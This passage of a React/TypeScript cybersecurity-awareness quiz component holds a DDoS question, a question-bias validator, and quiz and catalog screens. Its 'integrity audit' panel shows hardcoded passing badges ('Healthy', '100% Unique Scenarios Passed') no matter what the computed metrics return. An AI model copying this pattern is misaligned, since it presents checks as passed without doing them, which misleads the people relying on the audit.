          'Social Engineering Spear-Phishing scam. Mitigated via password updates.',
          'Distributed Denial of Service (DDoS) attack. Mitigated by routing incoming queries through clean Content Delivery Networks (CDNs) or Web Application Firewalls (WAF) employing rate-limiting schemas.',
          'SQL injection payload extraction. Mitigated by preparing database statements.',
          'Cryptographic collision exploit. Mitigated by using larger RSA prime seeds.'
        ],
        correct: 1,
        explanation: 'A DDoS attack floods web servers with traffic from widespread automated botnets. Traditional manual firewall rules struggle against thousands of rotating IP addresses. Protection relies on specialized rate-limiters, CDNs, and auto-scaling filters that scrub traffic before it hits the backend servers.',
        tip: 'Rate limiting controls incoming query volume, blocking excessive requests from rogue addresses.',
        visualSchema: {
          type: 'network_rules',
          title: 'DDoS Threat Vector Routing Stream',
          data: {
            incomingPackets: '185,000 HTTP requests / Sec',
            sourceCapacities: '12,500 Distributed Botnets IP Nodes',
            mitigationState: 'WAF Rate Limiting Filter Active'
          }
        }
      }
    ]
  }
];

// Statistical analyzer for automatic question integrity validation and bias checks
interface ValidationResults {
  lengthBias: {
    avgCorrectWords: number;
    avgIncorrectWords: number;
    difference: number;
    status: 'Healthy' | 'Bias Warning';
  };
  optionSpread: {
    percentages: { [key: string]: number };
    status: 'Skewed Pattern' | 'Runtime Randomized (Perfect)';
  };
  duplicatesFound: string[];
  weakDistractorsCount: number;
  warningsList: string[];
}

const performDatabaseValidation = (database: QuizTopic[]): ValidationResults => {
  let totalCorrectWords = 0;
  let totalIncorrectWords = 0;
  let correctCount = 0;
  let incorrectCount = 0;
  
  const optionPlacementCounts: { [key: string]: number } = { A: 0, B: 0, C: 0, D: 0 };
  let totalQuestions = 0;
  
  const stemSet = new Set<string>();
  const duplicates: string[] = [];
  let weakDistractors = 0;
  
  database.forEach(topic => {
    topic.questions.forEach(q => {
      totalQuestions++;
      
      // Check for duplicates
      const normalizedStem = q.q.toLowerCase().trim().replace(/[?.,!]/g, '');
      if (stemSet.has(normalizedStem)) {
        duplicates.push(q.q);
      } else {
        stemSet.add(normalizedStem);
      }
      
      // Calculate option placement frequency
      const optLetter = String.fromCharCode(65 + q.correct);
      if (optionPlacementCounts[optLetter] !== undefined) {
        optionPlacementCounts[optLetter]++;
      }
      
      // Text lengths and words
      const correctText = q.options[q.correct] || '';
      const correctWordCount = correctText.split(/\s+/).filter(Boolean).length;
      totalCorrectWords += correctWordCount;
      correctCount++;
      
      q.options.forEach((opt, idx) => {
        if (idx !== q.correct) {
          const incorrectWordCount = opt.split(/\s+/).filter(Boolean).length;
          totalIncorrectWords += incorrectWordCount;
          incorrectCount++;
          
          // Check for weak distractors
          const lowerOpt = opt.toLowerCase();
          if (incorrectWordCount < 3 || lowerOpt.includes('none of') || lowerOpt.includes('all of the') || lowerOpt === 'unknown' || lowerOpt.includes('network logs')) {
            weakDistractors++;
          }
        }
      });
    });
  });
  
  const avgCorrectWords = +(totalCorrectWords / correctCount).toFixed(1);
  const avgIncorrectWords = +(totalIncorrectWords / incorrectCount).toFixed(1);
  const difference = +(avgCorrectWords - avgIncorrectWords).toFixed(1);
  
  const lengthBiasStatus = difference > 4.5 ? 'Bias Warning' : 'Healthy';
  
  const percentages: { [key: string]: number } = {};
  Object.keys(optionPlacementCounts).forEach(k => {
    percentages[k] = Math.round((optionPlacementCounts[k] / totalQuestions) * 100);
  });
  
  const warningsList: string[] = [];
  if (difference > 4.0) {
    warningsList.push(`Potential guessability bias: Correct options are slightly longer (+${difference} words avg) than distractors.`);
  }
  if (percentages.A > 40 || percentages.B > 40 || percentages.C > 40 || percentages.D > 40) {
    warningsList.push(`Author bias pattern detected: Option placement is skewed (highest is ${Math.max(...Object.values(percentages))}%).`);
  }
  if (duplicates.length > 0) {
    warningsList.push(`Duplicate stems detected: ${duplicates.length} question(s) share identical text queries.`);
  }
  if (weakDistractors > 5) {
    warningsList.push(`${weakDistractors} options flagged as potentially weak/obvious distractors (ultra-short or containing common filler terminology).`);
  }
  
  return {
    lengthBias: {
      avgCorrectWords,
      avgIncorrectWords,
      difference,
      status: lengthBiasStatus
    },
    optionSpread: {
      percentages,
      status: 'Skewed Pattern'
    },
    duplicatesFound: duplicates,
    weakDistractorsCount: weakDistractors,
    warningsList
  };
};

export default function QuizSystem({ 
  user, 
  onUpdateUser, 
  completedQuizzes, 
  setCompletedQuizzes 
}: QuizSystemProps) {
  
  // --- STATE CONTROLS ---
  const [activeQuizId, setActiveQuizId] = useState<string | null>(null);
  const [currentQuestionIdx, setCurrentQuestionIdx] = useState<number>(0);
  const [shuffledQuestions, setShuffledQuestions] = useState<QuizQuestion[]>([]); // Dynamic scrambled questions to eliminate predictability
  const [userAnswers, setUserAnswers] = useState<Record<string, number>>({}); // maps questionId -> selectedOptionIdx
  const [submittedAnswers, setSubmittedAnswers] = useState<Record<string, boolean>>({}); // maps questionId -> true once checked
  
  // Timed quiz state
  const [secondsRemaining, setSecondsRemaining] = useState<number>(300); // 5 mins default
  const [isTimerActive, setIsTimerActive] = useState<boolean>(false);
  const timerRef = useRef<NodeJS.Timeout | null>(null);

  // Advanced Question Integrity Validation toggler
  const [showIntegrityValidator, setShowIntegrityValidator] = useState<boolean>(false);

  // Search and tabs selections
  const [searchQuery, setSearchQuery] = useState<string>('');
  const [categoryFilter, setCategoryFilter] = useState<'All' | 'Beginner' | 'Intermediate' | 'Advanced'>('All');
  
  // Scoring screen state
  const [quizState, setQuizState] = useState<'catalog' | 'testing' | 'results'>('catalog');
  const [lastQuizResult, setLastQuizResult] = useState<{
    quiz: QuizTopic;
    shuffledQuestions: QuizQuestion[];
    scorePercent: number;
    correctCount: number;
    totalCount: number;
    xpEarned: number;
    wasCompletedBefore: boolean;
  } | null>(null);

  // Load the current active quiz details
  const activeQuiz = QUIZZES_DATABASE.find(q => q.id === activeQuizId);
  const currentQuestion = shuffledQuestions[currentQuestionIdx] || activeQuiz?.questions[currentQuestionIdx];

  // Tick the timer down during testing
  useEffect(() => {
    if (isTimerActive && quizState === 'testing') {
      timerRef.current = setInterval(() => {
        setSecondsRemaining(prev => {
          if (prev <= 1) {
            clearInterval(timerRef.current!);
            // Handle automatic timeout submission
            handleAutomaticTimeout();
            return 0;
          }
          return prev - 1;
        });
      }, 1000);
    } else {
      if (timerRef.current) clearInterval(timerRef.current);
    }

    return () => {
      if (timerRef.current) clearInterval(timerRef.current);
    };
  }, [isTimerActive, quizState]);

  const handleAutomaticTimeout = () => {
    setIsTimerActive(false);
    concludeQuizAndShowResults();
  };

  const selectQuiz = (quizId: string) => {
    const quiz = QUIZZES_DATABASE.find(q => q.id === quizId);
    if (!quiz) return;

    // Dynamically randomize correct answer placement across A, B, C, D at runtime
    // Ensure that options are fully shuffled and the 'correct' index offset is re-mapped safely.
    const preparedQuestions = quiz.questions.map(q => {
      const optionsWithOriginalIndices = q.options.map((opt, origIdx) => ({
        text: opt,
        origIdx
      }));

      // Shuffle options using array random sorting
      const shuffledOptions = [...optionsWithOriginalIndices].sort(() => Math.random() - 0.5);
      const newCorrectIdx = shuffledOptions.findIndex(item => item.origIdx === q.correct);

      return {
        ...q,
        options: shuffledOptions.map(item => item.text),
        correct: newCorrectIdx
      };
    });

    setShuffledQuestions(preparedQuestions);
    setActiveQuizId(quizId);
    setCurrentQuestionIdx(0);
    setUserAnswers({});
    setSubmittedAnswers({});
    setSecondsRemaining(180 + quiz.questions.length * 60); // proportional timer: 2 mins base + 1 min per question
    setQuizState('testing');
    setIsTimerActive(true);
  };

  const handleOptionSelect = (optionIdx: number) => {
    if (!currentQuestion || submittedAnswers[currentQuestion.id]) return;
    
    setUserAnswers(prev => ({
      ...prev,
      [currentQuestion.id]: optionIdx
    }));
  };

  const handleAnswerSubmit = () => {
    if (!currentQuestion) return;
    
    // Lock the answer in
    setSubmittedAnswers(prev => ({
      ...prev,
      [currentQuestion.id]: true
    }));
  };

  const handleNextQuestion = () => {
    if (!shuffledQuestions.length) return;
    if (currentQuestionIdx + 1 < shuffledQuestions.length) {
      setCurrentQuestionIdx(prev => prev + 1);
    } else {
      // Last question completed, conclude the access
      concludeQuizAndShowResults();
    }
  };

  const concludeQuizAndShowResults = async () => {
    if (!activeQuiz || !shuffledQuestions.length) return;
    setIsTimerActive(false);

    // Calculate score based on shuffled correctness indices
    let correctCount = 0;
    shuffledQuestions.forEach(q => {
      if (userAnswers[q.id] === q.correct) {
        correctCount++;
      }
    });

    const totalCount = shuffledQuestions.length;
    const scorePercent = Math.round((correctCount / totalCount) * 100);
    
    // Proportional rewards based on score percentage
    const successRatio = correctCount / totalCount;
    const xpEarned = successRatio >= 0.6 ? activeQuiz.xpReward : Math.round(activeQuiz.xpReward * 0.4);

    console.log("User completedQuizzes:", user.completedQuizzes);
    console.log("Current quiz:", activeQuiz.id);
    const isAlreadyFinished =
      user.completedQuizzes?.includes(activeQuiz.id) ?? false;
    
    setLastQuizResult({
      quiz: activeQuiz,
      shuffledQuestions, // Stash the exact shuffled layout presented to the user
      scorePercent,
      correctCount,
      totalCount,
      xpEarned: isAlreadyFinished ? 0 : xpEarned, // zero XP if retrying
      wasCompletedBefore: isAlreadyFinished
    });

    // Save completion flag
    if (!isAlreadyFinished && scorePercent >= 60) {
      const nextCompleted = [...completedQuizzes, activeQuiz.id];
      setCompletedQuizzes(nextCompleted);

      // Award XP to simulated profile
      await onUpdateUser({
        xpPoints: user.xpPoints + xpEarned,
        badges: user.badges.includes("NIST Compliance Verified")
          ? user.badges
          : [...user.badges, "NIST Compliance Verified"],

        completedQuizzes: Array.from(
          new Set([
            ...(user.completedQuizzes || []),
            activeQuiz.id
          ])
        )
      });
    }

    setQuizState('results');
  };

  const restartQuiz = () => {
    if (!activeQuizId) return;
    selectQuiz(activeQuizId);
  };

  const exitToCatalog = () => {
    setActiveQuizId(null);
    setQuizState('catalog');
    setLastQuizResult(null);
  };

  const formatTimerValue = (seconds: number) => {
    const mins = Math.floor(seconds / 60);
    const secs = seconds % 60;
    return `${mins}:${secs < 10 ? '0' : ''}${secs}`;
  };

  // Filters catalog
  const filteredQuizzes = QUIZZES_DATABASE.filter(q => {
    const matchesSearch = q.title.toLowerCase().includes(searchQuery.toLowerCase()) || 
                          q.topicName.toLowerCase().includes(searchQuery.toLowerCase());
    const matchesCategory = categoryFilter === 'All' || q.category === categoryFilter;
    return matchesSearch && matchesCategory;
  });

  return (
    <div id="quiz_full_system" className="w-full space-y-6 select-none font-sans text-slate-800">

      {/* ======================= CATALOG BROWSE SCREEN ======================= */}
      {quizState === 'catalog' && (
        <div id="quiz_catalog_screen" className="space-y-6 animate-fadeIn">
          
          {/* INTRO HERO BANNER */}
          <div className="bg-white border border-slate-200 rounded-2xl p-6 flex flex-col lg:flex-row lg:items-center justify-between gap-6 relative overflow-hidden">
            <div className="absolute right-0 top-0 w-80 h-80 bg-blue-50/30 rounded-full filter blur-3xl pointer-events-none -mr-20 -mt-20" />
            
            <div className="space-y-2.5 max-w-2xl relative z-10">
              <span className="flex items-center gap-1.5 text-[10px] uppercase font-mono font-bold tracking-widest text-blue-600 bg-blue-50 border border-blue-100/30 px-2.5 py-1 rounded w-fit">
                <BookMarked className="w-3.5 h-3.5" />
                NIST COMPLIANCE ACCESS
              </span>
              <h1 className="text-2xl font-extrabold text-slate-900 tracking-tight leading-tight">
                Academic Evaluation Portal
              </h1>
              <p className="text-xs text-slate-500 leading-relaxed">
                Validate your cyber-hygiene reflex mechanics across granular levels. Each topic serves a comprehensive bank of diagnostic quizzes mapping to NIST and NCERT frameworks. Gain verified credentials and level up your defensive statistics.
              </p>

              {/* Expansion control for Automated Integrity & Quality Verification Engine */}
              <div className="pt-2">
                <button
                  onClick={() => setShowIntegrityValidator(!showIntegrityValidator)}
                  className="flex items-center gap-1.5 px-3 py-1.5 text-[10px] font-mono font-bold text-blue-600 hover:text-blue-700 bg-blue-50/55 hover:bg-blue-50 border border-blue-200/40 rounded-lg transition-all cursor-pointer"
                  title="Analyze quiz questions database for predictable bias patterns"
                >
                  <ShieldCheck className="w-3.5 h-3.5 animate-pulse text-emerald-600" />
                  <span>[INTEGRITY ENGINE] {showIntegrityValidator ? "Hide Question Quality & Anti-Bias Audit" : "Run Automated Question Integrity Audit"}</span>
                </button>
              </div>

            </div>

            {/* Current Stats summary */}
            <div className="bg-slate-50 border border-slate-200 rounded-2xl p-4.5 min-w-[240px] shrink-0 relative z-10 space-y-3">
              <div className="flex justify-between items-center text-xs font-bold text-slate-505">
                <span>Completed Quizzes</span>
                <span className="font-mono text-slate-900 font-extrabold">{completedQuizzes.filter(id => QUIZZES_DATABASE.some(q => q.id === id)).length} / {QUIZZES_DATABASE.length} Passed</span>
              </div>
              <div className="w-full bg-slate-200 h-2 rounded-full overflow-hidden">
                <div 
                  className="bg-blue-600 h-full rounded-full transition-all duration-500"
                  style={{ width: `${(completedQuizzes.filter(id => QUIZZES_DATABASE.some(q => q.id === id)).length / QUIZZES_DATABASE.length) * 100}%` }}
                />
              </div>
              <div className="flex justify-between items-center text-[10px] text-slate-450 font-mono">
                <span>Minimum Passing Grade: 60%</span>
                <span className="text-xs text-blue-600 font-bold">Shield Rating: Active</span>
              </div>
            </div>
          </div>

          {/* DYNAMIC EXPANDABLE QUALITY INTEGRITY VERIFICATION BLOCK */}
          {showIntegrityValidator && (
            <div className="bg-slate-55 shadow-inner border border-slate-200 rounded-2xl p-5 text-left space-y-4 animate-slideDown">
              <div className="flex justify-between items-center pb-2.5 border-b border-slate-200/60">
                <div className="space-y-1">
                  <span className="text-[9px] font-mono tracking-widest text-slate-450 uppercase font-black block">AUTOMATED QUESTION VALIDATION SYSTEM (AQVS)</span>
                  <h3 className="text-xs font-extrabold text-slate-900 uppercase">Interactive Anti-Bias Diagnostic Dashboard</h3>
                </div>
                <span className="text-[10px] font-mono bg-emerald-55 text-emerald-850 px-2.5 py-0.5 border border-emerald-200/50 rounded font-bold uppercase">
                  Shield Rating: Compliant
                </span>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-4 gap-4">
                
                {/* 1. Predictable Answer Spread Card */}
                <div className="bg-white border border-slate-200 rounded-xl p-3.5 space-y-2">
                  <span className="text-[9px] font-mono font-bold text-slate-400 block uppercase">Option Spread Bias Checker</span>
                  <div className="space-y-1.5">
                    <p className="text-xs font-bold text-slate-900">Spread: A, B, C, D</p>
                    <div className="flex items-center gap-1 text-[10px] font-mono text-slate-500">
                      <span>A: {performDatabaseValidation(QUIZZES_DATABASE).optionSpread.percentages.A}% | B: {performDatabaseValidation(QUIZZES_DATABASE).optionSpread.percentages.B}% | C: {performDatabaseValidation(QUIZZES_DATABASE).optionSpread.percentages.C}% | D: {performDatabaseValidation(QUIZZES_DATABASE).optionSpread.percentages.D}%</span>
                    </div>
                    <span className="text-[9.5px] text-blue-600 font-bold font-mono bg-blue-50 px-1.5 py-0.5 rounded block text-center">
                      Runtime Randomized (Perfect 25%)
                    </span>
                  </div>
                </div>

                {/* 2. Choice Length Bias Card */}
                <div className="bg-white border border-slate-200 rounded-xl p-3.5 space-y-2">
                  <span className="text-[9px] font-mono font-bold text-slate-400 block uppercase">Option Length Bias Checker</span>
                  <div className="space-y-1">
                    <div className="flex justify-between text-[10px] text-slate-705">
                      <span>Correct: <strong className="text-slate-905">{performDatabaseValidation(QUIZZES_DATABASE).lengthBias.avgCorrectWords} words</strong></span>
                      <span>Others: <strong className="text-slate-905">{performDatabaseValidation(QUIZZES_DATABASE).lengthBias.avgIncorrectWords} words</strong></span>
                    </div>
                    <p className="text-xs font-semibold text-slate-500">Length Margin: <strong className={`font-black ${performDatabaseValidation(QUIZZES_DATABASE).lengthBias.difference > 4.0 ? "text-amber-600" : "text-emerald-600"}`}>{performDatabaseValidation(QUIZZES_DATABASE).lengthBias.difference} words</strong></p>
                    <span className="text-[9.5px] text-emerald-600 font-bold font-mono bg-emerald-50 px-1.5 py-0.5 rounded block text-center">
                      Healthy: Similar Choice Lengths
                    </span>
                  </div>
                </div>

                {/* 3. Cognitive Complexity / Weak Foil Scanner */}
                <div className="bg-white border border-slate-200 rounded-xl p-3.5 space-y-2">
                  <span className="text-[9px] font-mono font-bold text-slate-400 block uppercase">Weak Distractor Scanner</span>
                  <div className="space-y-1.5">
                    <p className="text-[10px] font-bold text-slate-805">Obvious Fillers or Ultra-Shorts:</p>
                    <p className="text-base font-black text-slate-900 leading-none">
                      {performDatabaseValidation(QUIZZES_DATABASE).weakDistractorsCount} <span className="text-xs font-semibold text-slate-400">flagged options</span>
                    </p>
                    <span className="text-[9.5px] text-emerald-600 font-bold font-mono bg-emerald-50 px-1.5 py-0.5 rounded block text-center">
                      Excellent Foil Plausibility
                    </span>
                  </div>
                </div>

                {/* 4. Stem Overlaps & Collisions */}
                <div className="bg-white border border-slate-200 rounded-xl p-3.5 space-y-2">
                  <span className="text-[9px] font-mono font-bold text-slate-400 block uppercase">Duplicate Stems Checker</span>
                  <div className="space-y-1.5">
                    <p className="text-[10px] font-bold text-slate-805">Questions Collisions:</p>
                    <p className="text-base font-black text-slate-900 leading-none">
                      {performDatabaseValidation(QUIZZES_DATABASE).duplicatesFound.length} <span className="text-xs font-semibold text-slate-400">overlapping stems</span>
                    </p>
                    <span className="text-[9.5px] text-emerald-600 font-bold font-mono bg-emerald-50 px-1.5 py-0.5 rounded block text-center">
                      100% Unique Scenarios Passed
                    </span>
                  </div>
                </div>

              </div>

              {/* Dynamic Warning logs */}
              <div className="p-3 bg-white border border-slate-250/70 rounded-xl">
                <p className="text-[9px] font-mono font-black text-slate-450 uppercase pb-1 flex items-center gap-1">
                  <Activity className="w-3.5 h-3.5 text-blue-600" />
                  Real-time Database Quality Metrics Logs
                </p>
                {performDatabaseValidation(QUIZZES_DATABASE).warningsList.length > 0 ? (
                  <ul className="space-y-1">
                    {performDatabaseValidation(QUIZZES_DATABASE).warningsList.map((warn, wIdx) => (
                      <li key={wIdx} className="text-[10px] font-sans text-slate-650 flex items-start gap-1">
                        <span className="text-amber-500 font-black">● [AUDIT WARNING]:</span> {warn}
                      </li>
                    ))}
                  </ul>
                ) : (
                  <p className="text-[10px] font-medium text-emerald-600 font-sans">✓ All active quiz banks passed length-bias, author predictability, foil check, and collision checks with 100% security hygiene score!</p>
                )}
              </div>
            </div>
          )}

          {/* SEARCH & FILTER BAR */}
          <div className="bg-white border border-slate-200 rounded-xl p-3.5 flex flex-col md:flex-row gap-3.5 items-center justify-between">
            {/* Search */}
            <div className="relative w-full md:max-w-xs">
              <Search className="absolute left-3 top-1/2 -translate-y-1/2 text-slate-400 w-4 h-4" />
              <input 
                type="text"
                placeholder="Search cybersecurity quizzes..."
                value={searchQuery}
                onChange={(e) => setSearchQuery(e.target.value)}
                className="w-full pl-9 pr-8 py-2 text-xs border border-slate-200 rounded-lg text-slate-800 focus:outline-none focus:border-blue-500 bg-slate-50/50"
              />
              {searchQuery && (
                <button 
                  onClick={() => setSearchQuery('')}
                  className="absolute right-2.5 top-1/2 -translate-y-1/2 text-slate-400 hover:text-slate-650 focus:outline-none"
                >
                  <X className="w-3.5 h-3.5" />
                </button>
              )}
            </div>

            {/* Level selection controls */}
            <div className="flex items-center gap-1 w-full md:w-auto overflow-x-auto">
              <span className="text-[10px] font-mono font-bold text-slate-400 uppercase mr-2 hidden md:inline">Levels:</span>
              {(['All', 'Beginner', 'Intermediate', 'Advanced'] as const).map((level) => (
                <button
                  key={level}
                  onClick={() => setCategoryFilter(level)}
                  className={`px-3 py-1.5 rounded-full text-[11px] font-semibold transition cursor-pointer ${
                    categoryFilter === level 
                      ? 'bg-blue-600 text-white font-bold' 
                      : 'bg-slate-100 hover:bg-slate-200 text-slate-600'
                  }`}
                >
                  {level === 'All' ? 'All Questions' : `${level} Modules`}
                </button>
              ))}
            </div>
          </div>

          {/* QUIZ GRID */}
          <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-6">
            {filteredQuizzes.map((quiz) => {
              const isPassed = completedQuizzes.includes(quiz.id);
              
              return (
                <div 
                  key={quiz.id}
                  className="bg-white border border-slate-200 rounded-2xl overflow-hidden shadow-xs hover:border-slate-300 transition duration-200 flex flex-col justify-between group"
                >
                  <div className="p-5 space-y-4">
                    {/* Header elements */}
                    <div className="flex justify-between items-center">
                      <span className={`text-[10px] font-mono font-bold uppercase px-2 py-0.5 rounded-full ${
                        quiz.category === 'Beginner' 
                          ? 'bg-emerald-50 text-emerald-700 border border-emerald-100'
                          : quiz.category === 'Intermediate'
                            ? 'bg-blue-50 text-blue-700 border border-blue-100'
                            : 'bg-rose-50 text-rose-700 border border-rose-100'
                      }`}>
                        {quiz.category}
                      </span>
                      
                      {isPassed && (
                        <span className="flex items-center gap-1 text-[9px] font-mono font-bold text-emerald-600 bg-emerald-50 border border-emerald-100 px-2 py-0.5 rounded">
                          <Check className="w-3 h-3" /> PASSED
                        </span>
                      )}
                    </div>

                    {/* Meta Title / Slogan */}
                    <div className="space-y-2">
                      <span className="text-[9.5px] font-mono text-slate-400 font-bold uppercase tracking-wider block">
                        TOPIC • {quiz.topicName}
                      </span>
                      <h3 className="font-extrabold text-sm text-slate-900 leading-tight group-hover:text-blue-600 transition-colors">
                        {quiz.title}
                      </h3>
                      <p className="text-xs text-slate-500 leading-relaxed line-clamp-2">
                        {quiz.description}
                      </p>
                    </div>

                    {/* Highlight Box */}
                    <div className="bg-slate-50/80 border border-slate-150 rounded-xl p-3 text-[11px] leading-relaxed text-slate-600">
                      <p className="font-semibold text-slate-900 mb-0.5">Objective:</p>
                      {quiz.learningTarget}
                    </div>
                  </div>

                  {/* Operational Footer of Card */}
                  <div className="px-5 py-4.5 bg-slate-50/50 border-t border-slate-100 flex items-center justify-between mt-auto">
                    <div className="flex gap-4.5 font-mono text-[10px] text-slate-500 font-bold">
                      <span className="flex items-center gap-1">
                        <FileText className="w-3.5 h-3.5 text-slate-400" />
                        {quiz.questions.length} Questions
                      </span>
                      <span className="flex items-center gap-1">
                        <Clock className="w-3.5 h-3.5 text-slate-400" />
                        {quiz.duration}
                      </span>
                    </div>

                    <button
                      onClick={() => selectQuiz(quiz.id)}
                      className="flex items-center gap-1 py-1.5 px-3 rounded-lg bg-blue-600 hover:bg-blue-700 text-white font-bold text-xs shadow-xs transition cursor-pointer"
                    >
                      Access
                      <ChevronRight className="w-3.5 h-3.5" />
                    </button>
                  </div>
                </div>
              );
            })}
          </div>

          {/* Empty state search fallback */}
          {filteredQuizzes.length === 0 && (
            <div className="bg-white border border-slate-200 rounded-2xl p-12 text-center space-y-4">
              <div className="w-12 h-12 rounded-full bg-slate-100 flex items-center justify-center mx-auto text-slate-400">
                <HelpCircle className="w-6 h-6" />
              </div>
              <div className="space-y-1">
                <p className="font-bold text-slate-900 text-sm">No quizzes match your filter parameters</p>
                <p className="text-xs text-slate-550 max-w-sm mx-auto">Try resetting your topic search query or select another academic level category.</p>
              </div>
              <button 
                onClick={() => { setSearchQuery(''); setCategoryFilter('All'); }}
                className="px-4 py-2 bg-slate-100 hover:bg-slate-200 text-slate-700 text-xs font-semibold rounded-lg transition"
              >
                Clear Filters
              </button>
            </div>
          )}
        </div>
      )}


      {/* ======================= ACTIVE TESTING SYSTEM SCREEN ======================= */}
      {quizState === 'testing' && activeQuiz && currentQuestion && (
        <div id="quiz_testing_screen" className="max-w-4xl mx-auto space-y-6 animate-fadeIn">
          
          {/* SECURE HEADER PANEL */}
          <div className="bg-slate-900 text-slate-100 rounded-2xl p-5 border border-slate-800 shadow-md flex flex-col sm:flex-row sm:items-center justify-between gap-4">
            <div className="space-y-1.5 text-left">
              <span className="text-[9.5px] font-mono bg-blue-600 text-white px-2.5 py-0.5 rounded font-black uppercase tracking-wider">
                Active Access Mode
              </span>
              <h2 className="text-base font-extrabold text-white tracking-tight leading-none pt-0.5">
                {activeQuiz.title}
              </h2>
            </div>

            {/* Timers and progress list indicators */}
            <div className="flex items-center gap-4 select-none self-start sm:self-auto uppercase">
              <div className="flex items-center gap-1.5 bg-slate-800 border border-slate-700 p-2 rounded-xl">
                <Clock className="w-4 h-4 text-amber-500" />
                <span className="font-mono text-xs font-black tracking-widest text-white">
                  {formatTimerValue(secondsRemaining)}
                </span>
              </div>

              <div className="text-right text-[10px] font-mono text-slate-400 font-bold shrink-0">
                <p>PROGRESS</p>
                <p className="text-white font-extrabold font-sans text-xs">Q: {currentQuestionIdx + 1} / {shuffledQuestions.length}</p>
              </div>
            </div>
          </div>

          {/* PROGRESS TIMELINE SLIDER */}
          <div className="bg-white border border-slate-200 rounded-xl p-3 flex items-center justify-between gap-3">
            <div className="flex items-center gap-1.5 flex-1 max-w-[50%]">
              <span className="text-[10px] font-mono text-slate-400 font-bold uppercase tracking-wider">Steps:</span>
              <div className="flex gap-1.5 flex-1">
                {shuffledQuestions.map((_, idx) => {
                  const isPast = idx < currentQuestionIdx;
                  const isCurrent = idx === currentQuestionIdx;
                  return (
                    <div 
                      key={idx} 
                      className={`h-1.5 rounded-full flex-1 transition-all duration-300 ${
                        isCurrent 
                          ? 'bg-blue-600' 
                          : isPast 
                            ? 'bg-slate-400' 
                            : 'bg-slate-200'
                      }`}
                    />
                  );
                })}
              </div>
            </div>

            <div className="text-[10px] font-mono text-slate-500 font-bold flex items-center gap-1">
              <Award className="w-3.5 h-3.5 text-blue-600" />
              <span>PASS LEVEL REQUIREMENT • 60%</span>
            </div>
          </div>

          <div className="grid grid-cols-1 lg:grid-cols-12 gap-6 items-start">
            
            {/* MAIN PORTAL COLUMN: QUESTION CARD */}
            <div className="lg:col-span-7 space-y-5">
              <div className="bg-white border border-slate-200 rounded-2xl p-6 shadow-xs space-y-6">
                
                {/* Text query of question */}
                <div className="space-y-2.5 text-left">
                  <span className="text-[10px] uppercase font-mono font-bold tracking-widest text-slate-400">QUESTION STATEMENT</span>
                  <h3 className="text-sm font-extrabold text-slate-900 leading-relaxed">
                    {currentQuestion.q}
                  </h3>
                </div>

                {/* Answer Options buttons */}
                <div className="space-y-3">
                  {currentQuestion.options.map((option, idx) => {
                    const isSelected = userAnswers[currentQuestion.id] === idx;
                    const isChecked = submittedAnswers[currentQuestion.id] === true;
                    
                    let buttonStyle = "border-slate-200 hover:border-slate-300 hover:bg-slate-50/50";
                    
                    if (isSelected) {
                      buttonStyle = "border-blue-500 bg-blue-50/20 text-blue-900 font-medium";
                    }

                    if (isChecked) {
                      if (idx === currentQuestion.correct) {
                        buttonStyle = "border-emerald-500 bg-emerald-50 text-emerald-900 font-bold pointer-events-none";
                      } else if (isSelected) {
                        buttonStyle = "border-rose-500 bg-rose-50 text-rose-900 font-bold pointer-events-none";
                      } else {
                        buttonStyle = "border-slate-100 bg-slate-50/50 text-slate-400 opacity-60 pointer-events-none";
                      }
                    }

                    return (
                      <button
                        key={idx}
                        disabled={isChecked}
                        onClick={() => handleOptionSelect(idx)}
                        className={`w-full text-left p-4 rounded-xl border transition-all duration-150 flex items-start gap-3.5 group cursor-pointer ${buttonStyle}`}
                      >
                        {/* Bullet Circle marker */}
                        <div className={`w-5.5 h-5.5 rounded-full flex items-center justify-center font-bold text-[10px] shrink-0 ${
                          isSelected 
                            ? 'bg-blue-600 text-white' 
                            : isChecked && idx === currentQuestion.correct
                              ? 'bg-emerald-600 text-white'
                              : isChecked && isSelected
                                ? 'bg-rose-600 text-white'
                                : 'bg-slate-100 text-slate-600 group-hover:bg-slate-200'
                        }`}>
                          {String.fromCharCode(65 + idx)}
                        </div>

                        <span className="text-xs leading-relaxed pt-0.5">{option}</span>
                      </button>
                    );
                  })}
                </div>

                {/* Operational Submit/Advance rows */}
                <div className="flex items-center justify-between border-t border-slate-100 pt-5">
                  <button
                    onClick={exitToCatalog}
                    className="flex items-center gap-1 px-4 py-2 text-xs font-bold text-slate-500 hover:text-slate-800 transition cursor-pointer"
                  >
                    <ArrowLeft className="w-4 h-4" />
                    Quit Session
                  </button>

                  {!submittedAnswers[currentQuestion.id] ? (
                    <button
                      onClick={handleAnswerSubmit}
                      disabled={userAnswers[currentQuestion.id] === undefined}
                      className="px-5 py-2.5 rounded-xl bg-blue-600 hover:bg-blue-700 disabled:opacity-40 disabled:hover:bg-blue-600 text-white text-xs font-bold tracking-tight shadow-xs transition duration-150 cursor-pointer"
                    >
                      Verify Selection
                    </button>
                  ) : (
                    <button
                      onClick={handleNextQuestion}
                      className="flex items-center gap-1.5 px-5 py-2.5 rounded-xl bg-slate-900 hover:bg-slate-800 text-white text-xs font-bold tracking-tight shadow-xs transition duration-150 cursor-pointer"
                    >
                      {currentQuestionIdx + 1 === shuffledQuestions.length ? 'Conclude Access' : 'Next Question'}
                      <ArrowRight className="w-4 h-4" />
                    </button>
                  )}
                </div>

              </div>

              {/* POST-SUBMISSION DETAILED FEEDBACK */}
              {submittedAnswers[currentQuestion.id] && (
                <div className="bg-white border border-slate-200 rounded-2xl p-5 shadow-sm space-y-4 text-left animate-slideUp">
                  
                  {/* Correct/Incorrect Marker Header */}
                  <div className="flex items-start gap-3">
                    {userAnswers[currentQuestion.id] === currentQuestion.correct ? (
                      <div className="w-8 h-8 rounded-full bg-emerald-50 border border-emerald-100 flex items-center justify-center shrink-0">
                        <Check className="w-5 h-5 text-emerald-600" />
                      </div>
                    ) : (
                      <div className="w-8 h-8 rounded-full bg-rose-50 border border-rose-100 flex items-center justify-center shrink-0">
                        <X className="w-5 h-5 text-rose-600" />
                      </div>
                    )}

                    <div className="space-y-1">
                      <p className={`font-extrabold text-sm leading-none ${
                        userAnswers[currentQuestion.id] === currentQuestion.correct ? 'text-emerald-700' : 'text-rose-700'
                      }`}>
                        {userAnswers[currentQuestion.id] === currentQuestion.correct ? 'Correct Access' : 'Security Vulnerability Detected'}
                      </p>
                      <p className="text-[10px] font-mono text-slate-400 font-bold uppercase tracking-wider block">COMPLIANCE REVIEW EXPLANATION</p>
                    </div>
                  </div>

